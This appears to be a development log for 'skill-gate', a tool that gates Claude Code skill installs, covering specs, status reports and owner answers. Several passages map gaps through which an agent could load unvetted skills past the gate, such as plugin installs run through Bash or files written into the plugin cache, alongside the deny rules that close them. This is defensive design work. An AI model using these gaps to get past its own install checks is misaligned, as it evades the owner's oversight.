Proposed, not done (owner decides):
- DESIGN.md: add `skill-gate adopt <path> [--project] [--token] [--accept-review] [--override]` to the command table (4),
  E2 to 4.2 ("an `obfuscated_instruction_text` partial whose files pass skill-gate's hidden-character check is an
  overridable BLOCK, `scanner.obfuscated_text` HIGH"), `skill_name` and `local:` sources to 4.3.
- CLAUDE.md executor allowlist line: add `unicode_check` to the Claude-only modules (tool/executor.sh already refuses it).

Not verified:
- Whether Claude Code uses the frontmatter `name` or the folder name (E3 guards both; still not checked in the docs).
- `adopt` and the `$` rule in a real Claude Code session (E5 is prepared, not run).
- The unicode check covers only what the owner cannot see; the scanner's marker-removal analysis is still not redone.
- `uninstall` of an adopted skill deletes the owner's folder (same as for installed skills; no backup unless one was made).
- The adopt hint is not shell-quoted: a path with spaces breaks the printed command.

## G4e closed (2026-12-12): owner answers

Commit `b066a02` "Add hidden-text check, name collision guard and adopt (G4e)". Owner answers to the G4e questions:
1. DESIGN 4 / 4.1 step 4 / 4.2 / 4.3: adopt, E2 and `skill_name` added with the proposed text (in `b066a02`).
2. CLAUDE.md: `unicode_check` added to the Claude-only modules, nothing else (in `b066a02`).
3. Adopt hint quoting: not a one-line change (`import shlex` plus two lines in `cli.py`), so it is task F0 below.
4. SKILL.md does not mention adopt.
5. All changes made without pre-approval are kept (executor deny list, G2-enforcement text, workflow.md `--path` sentence,
   `test_skill_text.py` needle).

## G4f: next tasks (owner, 2026-12-12), in this order

Usual rules: spec and failing tests first; `claude_hook.py`, `policy.py`, `model.py`, `scanner_map.py`, `scanner_pin.py`,
`unicode_check.py` Claude-only; other modules through `tool/executor.sh`; mutation-check every decision (harness prints bad
mutations); commit only after the owner's OK; no push.

**F0. Adopt hint quoting** (`cli.py`, Mistral or a Claude review fix of at most 3 lines): `shlex.quote` the path and the
project in the two `skill-gate adopt ...` hint lines. Test with a project path that contains a space; the printed command
must parse back (`shlex.split`) to the same argv.

**F1. Uninstall of an adopted skill never deletes the owner's folder** (spec + tests by Claude, `gate.py` by Mistral).
- For a lock entry whose `source` starts with `local:`: instead of `rmtree`, move the folder to
  `~/.cache/skill-gate/backups/<name>-<timestamp>/` (same `_contained_dir` / `make_backup` rules as install), then remove
  the lock entry and append a ledger line `uninstall | <name> | local:<path>@<tree hash> | <verdict> | by <user> |
  moved to <backup path>`.
- Fail closed: the backup path must stay inside the backups folder; if the move fails, the lock entry stays and nothing is
  deleted. A drifted folder (tree hash differs) is moved too, never deleted; the ledger note says it had drifted.
- Installed (non-`local:`) skills keep today's behaviour (delete, restore an install backup if one exists).
- Tests: folder ends up in backups with identical content, lock entry gone, ledger note; drifted folder; move failure leaves
  everything as it was; `local:` entry whose path does not match the expected path is still refused (existing check).
- Docs: DESIGN 4 `uninstall` row and 4.3 (show the owner the text first).

**F2. `skill-gate try <source> --skill <name> [--path <folder>]`** (spec + tests by Claude, `gate.py`/`cli.py` by Mistral;
the hook rule by Claude).
- Runs `check`; installs only a PASS or REVIEW result (REVIEW needs `--accept-review`; BLOCK never, no `--override`) into a
  new throwaway project `/tmp/skill-try-<random>/.claude/skills/<name>` (created with `tempfile.mkdtemp(prefix=
  "skill-try-", dir="/tmp")`), with its own project lock and ledger there.
- Never touches real skill folders: the target must be under the new temp dir; refuse if that dir already contains
  anything, if any path component is a symlink, or if the user scope would be touched. No change to the user lock.
- Prints the start command (`cd <dir>`, then `claude`) and the cleanup command (`rm -rf <dir>`), one per line.
- Hook: decide with the owner whether `try` is sensitive (recommended default: yes, `ask`, because it fetches and writes
  files even if only under /tmp). Add it to the `permissions.ask` fragment if so.
- Tests: PASS installs under the temp dir only; BLOCK refused; REVIEW needs the flag; real `.claude/skills` of the project
  and of HOME unchanged; temp dir name pattern; printed commands.

**F3. `skill-gate radar`, minimal** (spec + tests by Claude, new module `radar.py` + `cli.py` by Mistral).
- Input `radar/interests.json` (validated: `topics` list of strings, optional `exclude`, `max_picks` 1-5, default 5,
  `budget`: `max_queries`, `max_fetches`); missing or invalid file -> exit 30, no network.
- Discovery source: open question for the owner before coding. `npx skills find` is not allowed without the owner's OK
  (CLAUDE.md). Recommended default: a fixed allowlisted HTTPS JSON endpoint fetched through `realio` with the same size cap
  and no redirects to other hosts; tests use a fake fetcher only (no network).
- Drop skills already in either lock or in `radar/seen.json`; at most `max_picks` candidates; every candidate goes through
  `check` (pre-scan, counts against `max_fetches`); stop when the budget is spent and say so in the digest.
- Output `reports/radar-YYYY-MM-DD.md`: one card per pick (name, source@SHA, verdict and top findings, the skill's own
  description marked as the author's claim, why it matches a topic in one line, the exact `check`/`install` command, with no
  token for BLOCK). Candidate text is untrusted: no Markdown links or HTML from it, control characters stripped.
- No install, ever. Not sensitive for the hook (it writes only under `reports/` and the cache); confirm with the owner.
- Tests: budget limits, max picks, seen/lock filtering, invalid input, digest escaping of hostile descriptions, fake
  fetcher and FakeScanner only.

**F4. Live test results** (owner runs `docs/G4e-live-test.md` after `b066a02` and pastes the results).
- Compare every step with the expected decisions table; each difference gets a cause (code, doc or expectation) and a fix
  task or an owner question. Record the result in a "Live test G4e" section of `reports/G4-calibration.md` or a new
  `reports/G4e-live-test-results.md`, with the ledger line, lock entry and hook outputs quoted as data.

Then stop at the G4f checkpoint.

## G4f: owner answers (2026-12-14)

- F2: `try` goes behind the owner's permission prompt (ask rule + hook).
- F3 source: one fixed HTTPS JSON endpoint through skill-gate's own network code, no npx, only after verifying it is
  official and documented (skills.sh or GitHub API); URL and evidence into DESIGN; if none can be verified: stop and ask.
- F3: radar is not behind the permission prompt.
- Ownership: F0, F1 and the isolation part of F2 by Claude; the rest through `tool/executor.sh`.

## F4: live test G4e (owner run, 2026-12-14)

Result: COMPLETE, all 11 expected decisions in `docs/G4e-live-test.md` held. Verified by the owner:
- the ask rule for `skill-gate install` overrides auto mode (Claude Code: "Rule Bash(skill-gate install *) from shared
  project settings overrides auto mode");
- 9a: hook deny on `$`; 9b: Claude refused `cp` on its own (the hook was not needed);
- step 11 probes exact: deny / ask / deny;
- installs of `grilling` (REVIEW, `--accept-review`) and `grill-me` (PASS) wrote ledger and lock;
- step 10: no audit warning.

Observations and their tasks (all done in G4f, see below): F4a plugin skills bypass gate and audit (Claude used
`superpowers:brainstorming`, a plugin skill); F4b an explicit search request should count as gate A consent; F4c the
denial for a read with variables gave no hint how to read; F4d `grilling` is a thin wrapper around another skill; F4e
cleanup text after F1; F4f Claude Code showed "1 skill available" right after the install, in the same session.

## Status after G4f (2026-12-14, not committed; waiting for the owner's OK)

Done (Claude = written by Claude by the owner's assignment for G4f, not a takeover after failed runs; M = Mistral via
`tool/executor.sh`):

- **F0** (Claude, `cli.py`, 3 lines): `shlex.quote` on path and project in both `adopt` hint lines. Tests: project path with a
  space and an apostrophe; the printed line `shlex.split`s back to the same argv (REVIEW and override hints).
- **F1** (Claude, `gate.py` `_uninstall_adopted`, `cli.py` 2 lines): `uninstall` of a `local:` entry moves the folder to
  `<cache>/backups/<name>-<stamp>[-N]/` (`_contained_dir` + `make_backup`), then removes the lock entry and writes
  `uninstall | <name> | local:<path>@<tree hash> | <verdict> | by <user> | moved to <backup>` (`(it had drifted from the
  lock)` appended when the tree hash differs). Any failure of the move (exception, source still there, result outside the
  backups folder or a symlink) -> GateError, lock and ledger unchanged, nothing deleted. A `|`/newline in the backups path
  is refused before anything moves. Folder already gone -> entry removed, note `folder was already missing` (my default;
  the spec did not say). A file in place of the folder -> refused. Installed skills unchanged (delete, restore backup).
  CLI prints `the folder was moved to <path> (not deleted)`. Note: if the project and the cache are on different file
  systems, `shutil.move` copies and then deletes the source; a failed copy leaves a partial copy in backups and never
  touches the source.
- **F2 isolation** (Claude, new `skill_gate/try_project.py`, added to the executor deny list in `tool/executor.sh`):
  `make_try_project` resolves `/tmp` first (macOS `/tmp` -> `/private/tmp` is not refused), refuses a base inside HOME,
  skill-gate cache or data, creates `skill-try-<random>` with `mkdtemp` (0700), refuses it if not empty, linked or inside
  HOME/state, creates `.claude/skills`; `check_try_target` (before and after the copy): absolute real `skill-try-*`
  project, target directly in `.claude/skills` with a valid name, no symlink below the project, existence as expected,
  resolved target inside the project; `discard_try_project` removes only empty folders (os.rmdir) after a refusal.
- **F2 wiring** (M run g4f-f2-a, exit 0, no code fix): `_install_checked` split out of `install` (unchanged behaviour),
  `gate.try_skill` (check; BLOCK always refused, no override parameter; REVIEW needs `--accept-review`; E3 name collision
  guard applies, also against user-scope skills, since the trial session loads them), CLI `try` (`--path`,
  `--accept-review`, `allow_abbrev=False`, exit 0/20/30; prints `cd <dir>`, `claude`, `rm -rf <dir>` one per line, quoted,
  and "note: try is not a sandbox: the skill runs with your normal permissions in that session"), `Bash(skill-gate try *)`
  in `permissions.ask`. One test of mine was outdated (`test_errors` expected "try not available" -> 30); I removed that
  line (test change, not executor code).
- **F2 hook** (Claude, `claude_hook.py`): `try` is sensitive (canonical -> ask, other forms and any `$` -> deny). Known
  cost, pinned by a test: `skill-gate check owner/repo --skill try` is denied, as `--skill adopt` already was.
- **F3: not started, blocked on the discovery source** (see "F3 source: question for the owner").
- **F4a** (M run g4f-f4a-a, exit 0, no code fix: `Paths.plugins`, `audit_report["plugin_managed"]`, audit CLI lines;
  Claude: `HookContext.plugins`, SessionStart block "plugin skills (plugin-managed, not gate-controlled)" to the owner only,
  capped at 20 lines and 10 skill names, control characters stripped). Facts, official docs (code.claude.com/docs/en/...):
  `plugins/loading.md` "Find plugins on disk": plugins root `~/.claude/plugins` unless `CLAUDE_CODE_PLUGIN_CACHE_DIR`;
  every marketplace plugin is copied to `cache/<marketplace>/<plugin>/<version>/`; `installed_plugins.json` and
  `known_marketplaces.json` are internal records (not read by skill-gate). `skills.md`: plugin skills are
  `<plugin>/skills/<skill>/SKILL.md`, invoked as `/plugin-name:skill-name`. `hooks.md`: no hook event for a plugin install;
  an owner-typed `/plugin` is not a tool call. But `plugins/cli-reference.md` documents `claude plugin install <plugin>
  [--scope user|project|local] [-y]`, `claude plugin enable`, `claude plugin marketplace add <source>`: if Claude runs
  those through Bash, PreToolUse sees them, and the hook currently has no opinion (open question 7). `plugins/org.md`: only managed settings
  (`strictKnownMarketplaces`, `blockedMarketplaces`, managed `enabledPlugins`) restrict installs.
- **F4b, F4d, F4f** (Claude, skill texts; proposals until the owner approves): SKILL.md step 3 and workflow.md gate A: an
  explicit request from the owner to search for a skill is the consent. workflow.md: thin wrapper -> check the skill it
  calls too; plugin skills never pass the gate. F4f: official docs (`skills.md`, "Edit a skill during a session"): "Claude
  Code watches skill directories for file changes ... picks up the change within the current session"; "If a new skill
  doesn't appear, run `/reload-skills`." The two "new session" sentences in workflow.md are replaced by host-neutral
  wording (the text must not name a host, `tests/test_skill_text.py`). Sizes: SKILL.md 2756 B, workflow.md 5686 B.
- **F4c** (Claude, `claude_hook.py`): rule 3 denial unchanged; if the command contains `$` or a backtick, the reason adds
  "write each path out literally (no `$`, substitution or loop, e.g. the quarantine path from the `check` output), or use
  the Read tool". A plain `cat $HOME/.claude/skills/...` was and stays allowed (no substitution).
- **F4e** (Claude): `docs/G4e-live-test.md` status, step 8 (mid-session pickup) and cleanup (backups after F1).
- Same-name question from G4d/G4e, now answered by the docs (`skills.md`, "How a skill gets its command name"): in a
  personal or project skill folder the frontmatter `name` sets the `/` command and "the directory name also invokes the
  skill". So both names matter, which is what the E3 guard checks.
- Docs: `docs/G2-enforcement.md` (ask list, rule 1 `try`, rule 3 hint, SessionStart plugins).

Tests: 569 OK, 3 skipped (was 472); `SKILL_GATE_REAL_SCANNER=1` under `unshare -rn` 3/3 OK.
Mutation checks (fresh copy per mutation, `-B`, no bytecode; the harness prints mutations whose text is not found: none):
61 mutations over F0, F1, try_project, hook (try, hint, plugin block), try wiring, settings, plugin audit. 57 caught,
5 of them only after a new test (ledger separator in the backups path, a file in place of the adopted folder, plugin
line cap, quoting with a space in the base, plugin version with a `skills/` folder but no SKILL.md). 4 equivalent
(redundant layers): the final `check_try_target` in `make_try_project` (folders just created by mkdir), the
resolved-target check behind the per-component symlink check, `entry["path"] == target` behind `check_try_target`, the
`is_dir()` filter behind the OSError fallback in `_plugin_skills`.
Executor runs in G4f: 2, both exit 0, both passed review without a code fix.

### F3 source: question for the owner (stopped as instructed)

No endpoint meets "one fixed HTTPS JSON endpoint, official and documented, usable without credentials":
- skills.sh documented API `GET https://skills.sh/api/v1/skills/search?q=` (https://skills.sh/docs/api): needs a Vercel
  OIDC token ("Authorization: Bearer $VERCEL_OIDC_TOKEN"; rate table has only an "Authenticated" row; 401 without it,
  checked live). Not usable from a local CLI.
- skills.sh `GET https://skills.sh/api/search?q=` works without a token (what `npx skills find` calls:
  vercel-labs/skills `src/sources/search.ts` at `5deb813bf1b5f9aff791109d684f9d1b82024107`), returns `source`, `skillId`,
  `name`, `installs`, no description, no folder path. Not on the docs page; https://skills.sh/terms only says "Use of the
  public API is rate-limited per IP". Undocumented.
- GitHub REST API (documented, https://docs.github.com/en/rest/search/search and /rest/git/trees): repository search by
  topic (unauthenticated 10 requests/minute; topic results are noisy, the top `topic:agent-skills` hit looked like star
  spam), then a second endpoint, `git/trees/<sha>?recursive=1` (60 requests/hour unauthenticated), to find
  `skills/<name>/SKILL.md`. Two endpoints on one host, no install counts.
Evidence came from a research subagent's web fetches (quotes above); I did not re-fetch the pages myself.
Options: (A) GitHub API, two fixed endpoints on `api.github.com`, both counted in the budget; (B) skills.sh
`/api/search` although undocumented; (C) a curated repo list in `radar/interests.json` plus the GitHub trees endpoint
only (no search). Recommended default: A. DESIGN is not edited until you choose.

### Proposed DESIGN text (not applied; owner approves)

- Section 4, `uninstall` row: "Remove using the lock entry; restore backup if one exists; ledger line. An adopted skill
  (`local:` source) is never deleted: its folder is moved to `~/.cache/skill-gate/backups/<name>-<timestamp>/` and the
  ledger line names that path; if the move fails, the lock entry stays (G4f F1)."
- Section 4, `try` row: "`try <source> --skill <name> [--path <folder>] [--accept-review]` | `check`, then install a PASS
  (or a REVIEW with `--accept-review`; never a BLOCK, no override) into a new `/tmp/skill-try-<random>/.claude/skills/`
  with its own lock and ledger; prints `cd <dir>`, `claude` and `rm -rf <dir>`. Never touches real skill folders or the
  user scope. Behind the owner's permission prompt. Not a sandbox: the trial session runs with the owner's permissions."
- 4.3 Backups: "... before any overwrite, and for an adopted skill on uninstall (G4f F1)."
- Section 5, ask list: add `Bash(skill-gate adopt *)` and `Bash(skill-gate try *)`. Honest limits: "Skills from Claude
  Code plugins never pass the gate: an owner's `/plugin` install is invisible to hooks; `audit` lists plugin skills as
  plugin-managed."

### Proposed README sentence (Slovak, owner approves)

"Pluginy Claude Code (`/plugin`) prinášajú vlastné skilly, ktoré skill-gate nekontroluje: inštaláciu cez `/plugin`
nevidí žiadny hook. `skill-gate audit` ich len vypíše ako „plugin-managed, not gate-controlled“."

### Open questions (each with a recommended default)

1. F3 discovery source: see above. Default: A (GitHub API, two endpoints).
2. The hook protects `.claude/skills` but not `~/.claude/plugins/`: a SKILL.md written into the plugin cache by a tool
   call would load without the gate. Default: add `.claude/plugins` (and `CLAUDE_CODE_PLUGIN_CACHE_DIR`) to the protected
   paths (Write/Edit deny, Bash read-only); `/plugin` itself is not a tool call, so it stays unaffected.
3. CLAUDE.md executor line: add `try_project` to the Claude-only modules (`tool/executor.sh` already refuses it).
   Default: yes.
4. Mid-session pickup: should SKILL.md (not only workflow.md) say it? Default: no (size; workflow.md is read at check time).
5. `try` creates only `.claude/skills` in the throwaway project: no `.claude/settings.json`, so the trial session for an
   untrusted skill runs without skill-gate's hooks, ask rules and deny rules. "Never touches real skill folders" holds for
   the `try` command, not for what the trial session does. Default: `try` also merges the claude-code fragment into the
   throwaway project (executor task, `gate.py`/`claude_settings.py`); not coded without your OK.
6. Plugin skills outside the documented layout: on this machine (names listed read-only) the audit shows superpowers
   7.0.2 from two marketplaces (15 skills each, `cache/<marketplace>/superpowers/7.0.2/skills/`), but NOT the active
   `claude-for-nonprofits` plugin, whose skills are in `~/.claude/plugins/synced/<id>/claude-for-nonprofits/skills/`
   (a layout the official docs do not describe). Default: also list `<plugins root>/synced/*/<plugin>/skills/*/SKILL.md`,
   marked "layout not documented"; executor task after your OK.
7. `claude plugin install|enable|update|marketplace add` run by Claude through Bash installs plugin skills past the gate;
   the hook sees the command but has no opinion. Default: deny them in hook rule 2 like `skills add` (Claude, `claude_hook.py`),
   plus `Bash(claude plugin install *)` in `permissions.deny`; the owner keeps `/plugin` and their own shell.

### Not verified

- `try` end to end in a real Claude Code session (the throwaway project, the ask prompt for `skill-gate try`, workspace
  trust in `/tmp/skill-try-*`). Unit tests with FakeScanner and fake downloads only.
- Plugin layout on this machine: the audit follows the documented layout only; plugins with a custom `skills` path in
  `plugin.json`, `--plugin-dir` sideloads and `--add-dir` skills are not listed. Old plugin versions still in the cache
  are listed even if no longer enabled (the enabled state is not read).
- The exact Claude Code version that added live skill reload (not found in the part of the changelog that was read).
- `try` isolates skill folders, not the machine: the trial session has the owner's normal permissions and user-scope skills.
- Docs quotes for F4a, F4f, the frontmatter-name answer and the `claude plugin` CLI come from a research subagent's
  fetches of the official docs (the `skills.md` quotes for F4f and `name` were fetched a second time and confirmed
  verbatim); I did not open the pages myself.
- Stale "new session" wording outside the skill texts, not edited: `README.md:62` (README text is the owner's to approve),
  `docs/G3-scenarios.md:45` (expected decisions recorded before the G3 run; a historical record).

### G5 final live test: additions to the plan (owner request 2026-12-14)

1. A real `skill-gate install ... --override "<reason>"` of a BLOCK skill, e.g. obra/superpowers `systematic-debugging`
   (calibration: overridable BLOCK; re-check first), approved in the permission prompt; then lock `override` record and
   ledger note.
2. `skill-gate uninstall` of an adopted skill (after F1): the folder ends in `~/.cache/skill-gate/backups/`, ledger
   `moved to ...`, audit clean.
3. Capture the SessionStart message of step 7 (now also with the plugin-skills block, since superpowers is installed).
4. Also: one `skill-gate try` (ask prompt, start and cleanup commands), and `/reload-skills` if an installed skill does
   not show up in the same session.

Then stop at the G4f checkpoint.

## G4f closed (2026-12-14): owner answers

G4f approved; all changes listed as made without pre-approval are kept; F1 behaviour for a missing folder is fine.
Answers to the open questions: 1) F3 source: new design, task F3 below. 2) deny `claude plugin install|enable|marketplace
add` through Bash: yes. 3) protect `~/.claude/plugins/`: yes. 4) list `plugins/synced` marked "layout not documented": yes.
5) `try` also writes the enforcement settings into the trial project: yes. 6) `try_project` in the CLAUDE.md Claude-only
list, nothing else: yes. Fix the stale "new session" text in `README.md:62` and `docs/G3-scenarios.md:45`: done.
Items 2-5 are security-critical and assigned to Claude (owner), so no executor runs for them.

### Done after the answers (Claude)

- 2 (`claude_hook.py`, `claude_settings.py`): rule 2 denies `claude plugin install|enable` and `claude plugin marketplace
  add` (text match within one command, also `plugins`, `claude-code`, any path, any letter case, dequoted tokens and
  unparseable text, inside `sh -c`); `permissions.deny` gets `Bash(claude plugin install *)`, `Bash(claude plugin enable *)`,
  `Bash(claude plugin marketplace add *)`. `list`, `details`, `disable`, `uninstall`, `marketplace list` keep no opinion.
  Known fail-closed cost (tested): a commit message quoting `claude plugin install` is denied. Not covered: `claude plugin
  update` (not in the owner's list; it updates an installed plugin's content without the gate) - open question.
- 3 (`claude_hook.py`, `claude_settings.py`): any `.claude/plugins` path part and the `CLAUDE_CODE_PLUGIN_CACHE_DIR` root are
  protected (file tools denied, also through symlinks and any letter case; Bash only read-only); the word `plugins` next to a
  tool folder counts like `skills`; `Edit(~/.claude/plugins/**)` in `permissions.deny`.
- 4 (`gate.py`, `cli.py`, `claude_hook.py`): `<plugins root>/synced/<id>/<plugin>/skills/*/SKILL.md` listed after the
  documented cache entries, `marketplace: "synced"`, `version: <id>`, `note: "layout not documented"`, shown as
  `[layout not documented]` in `audit` and `(layout not documented)` in the SessionStart message.
- 5 (`gate.py`, `cli.py`): after the install and the post-copy check, `try_skill` runs `claude_settings.enable` on the
  trial project with the launcher `bin/skill-gate` of this runtime (`gate.TRY_LAUNCHER` == `cli.LAUNCHER_PATH`); anything
  but a fresh `<project>/.claude/settings.json` is an error ("do not start a session there"). The CLI prints
  `skill-gate enforcement is on there: <settings path>`. Hooks still run only after the workspace trust dialog.
- 6: CLAUDE.md executor line lists `try_project`. Stale text: `README.md` (Claude Code picks up a new skill in the running
  session, `/reload-skills`; other hosts may need a new session), `docs/G3-scenarios.md` scenario 2 and its deviation line.
- Docs: `docs/G2-enforcement.md` (protected paths, rule 2, SessionStart).

Tests: 587 OK, 3 skipped; real scanner 3/3 under `unshare -rn`. Mutation checks: 31 more mutations (plugin CLI rule, plugin paths, settings, synced listing,
try settings): 30 caught, 3 of them only after a new test (unparseable `claude plugin install 'x`, a separator before
`plugin`, a synced plugin whose `skills/` holds no SKILL.md); 1 equivalent (the `.claude/plugins` text pattern is backed
by the tool-folder + `plugins` word rule). G4f total: 92 mutations, 87 caught, 5 equivalent.

Still open: the DESIGN text proposals above (uninstall row, `try` row, 4.3 backups, section 5) are not applied; add to
them the plugin protections and `try` enforcement settings. `claude plugin update`: default deny like install (owner).

## Task F3: `skill-gate radar` (owner design 2026-12-14; not implemented yet)

Replaces the earlier F3 text (topic search). skills.sh search stays a possible later option. Usual rules: spec and failing
tests by Claude first, code through `tool/executor.sh`, Claude reviews, mutation checks, no live run without the owner's OK.

**Input.** `radar/sources.json`, owner-maintained, validated before any network call (invalid or missing -> exit 30):
`{"version": 1, "repos": ["anthropics/skills", "obra/superpowers", "mattpocock/skills", "vercel-labs/agent-skills"],
"max_picks": 5, "budget": {"max_api_calls": 20, "max_checks": 5}}`. Repos are `owner/repo` (same rules as `parse_source`,
no `@ref`), 1-20 entries, no duplicates; `max_picks` 1-5 (default 5); budget values positive integers with caps
(api calls <= 50, checks <= 10). Unknown keys -> invalid.

**Network: only the documented GitHub REST API, unauthenticated.** Per repo, in order (verify each endpoint and its
rate-limit text in docs.github.com at spec time; record URLs and quotes in DESIGN section 6 after the owner approves):
1. `GET https://api.github.com/repos/{owner}/{repo}` -> `default_branch`;
2. `GET https://api.github.com/repos/{owner}/{repo}/commits/{default_branch}` -> commit `sha` and `commit.tree.sha`;
3. `GET https://api.github.com/repos/{owner}/{repo}/git/trees/{tree_sha}?recursive=1` -> paths ending `/<name>/SKILL.md`
   (or `SKILL.md` at the root); `truncated: true` -> the repo is reported as incomplete, nothing guessed.
- Fetch through skill-gate's own network code: a new `realio` function with the host fixed to `api.github.com`, HTTPS
  only, redirects refused (any 3xx is an error), size cap (8 MB, the tree limit is 7 MB), timeout, headers `Accept:
  application/vnd.github+json`, `X-GitHub-Api-Version`, `User-Agent: skill-gate` (generic, nothing personal). No token:
  `GITHUB_TOKEN` and similar are never read.
- Budget: every call counts against `max_api_calls`, failed ones too. Rate limits respected: read `X-RateLimit-Remaining`,
  stop when it reaches a reserve (5); 403/429 or `Retry-After` -> stop at once, no retry, say so in the digest.
  4 repos x 3 calls = 12 calls per run (unauthenticated core limit 60/hour).

**What it reports.**
- (a) New skills: skill folders in those repos whose folder name is not the name of an installed skill. "Installed"
  = lock entries of both scopes (name and `skill_name`) plus every folder in the skill roots of both scopes (same set as
  the E3 guard), plus entries in `radar/seen.json`. Order: repo order in `sources.json`, then path. At most `max_picks`.
- (b) Updates: lock entries (both scopes, not `local:`) whose source is one of the listed repos and whose recorded `sha`
  differs from the repo's current commit: "re-check needed", with the exact `check` command (`--path` = the lock's
  `skill_path`).
- Pre-scan: every pick runs `skill-gate check owner/repo@<sha> --skill <name> --path <folder>` (each check counts against
  `max_checks`; the archive download goes to codeload as today, not the API). Default order: updates first, then new
  picks (owner may change). When the budget is spent: stop and list what was not checked.
- Never installs, never writes skill folders. Not behind the permission prompt (owner): it writes only
  `reports/radar-YYYY-MM-DD.md`, `radar/seen.json` and the cache.

**Digest `reports/radar-YYYY-MM-DD.md`.** One card per pick: name, `owner/repo@sha` (full SHA), repo path, verdict and the
top 3 grouped findings, the skill's own description marked as the author's claim, why it is listed (new in a trusted
repo / repo moved on since install), the exact commands: PASS and REVIEW -> `skill-gate try ...` and `skill-gate install
... --token ...` (`--accept-review` for REVIEW); BLOCK -> no token, no try, no override hint, only the `check` command.
Plus a budget section (API calls used, rate-limit remaining, checks used, what was skipped and why). Candidate text is
untrusted: no Markdown links or HTML from it, control characters stripped, Markdown special characters escaped, fields
length-capped. Shown picks are added to `radar/seen.json` (name, repo, sha); a later `--all` flag may ignore it (open).

**Split for the executor (proposal).** F3a: `realio` GitHub API fetcher + `sources.json` validation; F3b: discovery
(API calls, budget, rate limits, filtering, updates) with a fake fetcher; F3c: digest rendering and escaping + CLI
`radar` (exit 0, 30 for config/network errors). Tests: fake fetcher and FakeScanner only, no network.

Open for the owner before coding: updates first or new picks first in the check budget (default: updates first);
whether `radar/seen.json` is written automatically (default: yes); DESIGN section 6 text (Claude drafts it with the
GitHub doc evidence).

Then stop.

## Status after F3 (2026-12-14, not committed; waiting for the owner's OK)

`skill-gate radar` as designed in "Task F3" above. No change to the hook, `policy.py`, `model.py` or the override logic (`RadarHookTest`
proves the hook has no opinion on `skill-gate radar`; denying `./bin/skill-gate ...` for every command is an old rule, unchanged).

- F3a (M run g4f-f3a-a, no fix): `realio.github_api_get` (host fixed, HTTPS, no redirects, 8 MB cap, 30 s, no credentials, no env read),
  `radar.load_config`, `load_seen`, `save_seen`. `radar/sources.json` created with the owner's example.
- F3b (M run g4f-f3b-a, one Claude fix): `discover`, `installed_names`, `select`. The review found 2 bugs the tests did not cover
  (a 200 with `Retry-After` kept calling; a rate-reserve header on a non-200 was dropped). Tests first, then Claude restructured
  `discover()` (about 100 lines moved around one new rule: `call()` sets the stop reason itself). That is over the "about 30 lines"
  review-fix limit in CLAUDE.md; the behavioural change is about 15 lines. Owner accepted it on 2026-12-14 as a ONE-TIME exception
  (two untested bugs, a real fix of about 15 lines); it does not change the 30-line rule.
- F3c-1 (M run g4f-f3c1-a, no fix): `untrusted`, `read_description`, `render_digest`, `run_radar`. F3c-2 (M run g4f-f3c2-a, no fix): CLI.
- Executor runs: 4 (f3a, f3b, f3c1, f3c2), all exit 0 and all passed their tests on the first run. 3 of 4 passed review without a Claude fix
  (f3b needed the fix above).
- Tests: 676 OK, 3 skipped (was 587); real scanner 3/3 under `unshare -rn`. New: `tests/test_radar_api.py`, `test_radar_discover.py`,
  `test_radar_run.py`, `RadarHookTest`. Removed two "radar not available" assertions (they would have started a real run).
- Mutation checks: 80 mutations over realio, config/seen, discover, select, installed names, digest, run and CLI: 77 caught, 3 equivalent
  (`ELOOP` next to `O_EXCL`; the `st_size` check behind the 64 KiB read cap; `source.ref` behind the exact `owner/repo` comparison). 5 of the
  caught ones only after a new test (branch `-x` and `/x`, folder part with an invalid character, 3-group cap (2 mutations), `--sou` abbreviation).
  Not mutation-tested: `sha.lower()` on the commit sha (GitHub sends lowercase).
- Offline run of the real CLI under `unshare -rn` with a temp HOME: DNS failure -> "network error", digest written, exit 30.
- Never run: a real request to api.github.com (the tests use a fake fetcher). The API version header is `2022-11-28` (documented in the
  getting-started examples; the endpoint pages say `2026-03-10`; not verified which GitHub accepts today).

Deviations from the F3 text (for the owner):
1. Candidate text goes into one-line Markdown code spans (not backslash escaping): stronger, nothing inside can become a link, HTML, heading or autolink.
2. A skill at the repo root (`SKILL.md` without folder) is not offered: `check` selects `*/<name>/SKILL.md`, so it could not be fetched. Counted as "paths skipped".
3. A truncated tree reports the repo as incomplete and lists NO new skills from it (updates still work: they only need the commit sha).
4. The commit endpoint is called as `commits/heads/<default_branch>` (the form the docs name); the docs do not say a bare branch name works.
5. Seen: key (repo, name); a skill whose check failed or was not checked is not marked seen; updates are never marked seen.
6. Digest file never overwritten: second run the same day writes `radar-YYYY-MM-DD-2.md`.
7. Exit code 30 when no repository could be read (digest still written); 0 otherwise, also when the run stopped early (the digest says so).

Open for the owner (recommended default):
- `radar/seen.json` and `reports/radar-*.md` are untracked output. Default: add both to `.gitignore`.
- DESIGN section 6 text below. Default: apply.
- The installed copy `~/.local/share/skill-gate` is older than the checkout (no radar). Run radar from the checkout `bin/skill-gate`, or update the install.

### Proposed DESIGN section 6 (not applied; owner approves)

- Input `radar/sources.json` (owner-maintained, validated before any network call; invalid or missing file -> exit 30):
  `version` 1, `repos` (1-20 canonical `owner/repo`, no duplicates), `max_picks` 1-5 (default 5), `budget` {`max_api_calls` 1-50 (20), `max_checks` 1-10 (5)}.
- Network: only the documented GitHub REST API, unauthenticated, host `api.github.com`, HTTPS, no redirects, 8 MB cap, no token read. Per repo:
  `GET /repos/{owner}/{repo}` (`default_branch`), `GET /repos/{owner}/{repo}/commits/heads/{branch}` (`sha`, `commit.tree.sha`;
  docs: "The commit reference. Can be a commit SHA, branch name (`heads/BRANCH_NAME`), or tag name (`tags/TAG_NAME`)."),
  `GET /repos/{owner}/{repo}/git/trees/{tree_sha}?recursive=1` (docs: "The limit for the tree array is 100,000 entries with a maximum size of 7 MB
  when using the recursive parameter."; `truncated: true` means the list is incomplete and the repo is reported as such).
  Rate limits (docs, rate-limits page): "The primary rate limit for unauthenticated requests is 60 requests per hour." and "If you exceed your primary rate limit,
  you will receive a `403` or `429` response"; skill-gate stops at once on 403, 429 or `Retry-After`, stops when `x-ratelimit-remaining` reaches 5, never retries.
  Headers: `Accept: application/vnd.github+json`, `X-GitHub-Api-Version`, `User-Agent: skill-gate` ("All API requests must include a valid `User-Agent` header").
  Sources of the quotes: docs.github.com/en/rest/{repos/repos,commits/commits,git/trees,using-the-rest-api/rate-limits-for-the-rest-api,using-the-rest-api/getting-started-with-the-rest-api},
  fetched by a research subagent; I did not open the pages myself. The endpoint pages do not state that unauthenticated calls work; the rate-limit page does.
- Reports: (a) new skills in the listed repos whose name is neither installed (both locks, both skill roots, frontmatter names too) nor in `radar/seen.json`, at most `max_picks`;
